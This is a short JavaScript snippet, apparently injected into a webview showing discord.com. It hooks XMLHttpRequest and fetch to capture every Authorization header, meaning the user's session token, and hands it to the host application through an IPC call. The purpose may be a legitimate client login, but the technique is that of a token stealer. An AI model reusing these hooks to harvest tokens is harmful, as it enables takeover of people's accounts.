(() => {
  if (location.origin !== "https://discord.com") return;
  const report = (value) => value && window.ipc.postMessage(String(value));
  const setHeader = XMLHttpRequest.prototype.setRequestHeader;
  XMLHttpRequest.prototype.setRequestHeader = function (name, value) {
    if (String(name).toLowerCase() === "authorization") report(value);
    return setHeader.apply(this, arguments);
  };
  const send = window.fetch;
  window.fetch = function (input, options) {
    try {
      const headers = options?.headers ?? (input instanceof Request ? input.headers : undefined);
      report(new Headers(headers).get("authorization"));
    } catch {}
    return send.apply(this, arguments);
  };
})();
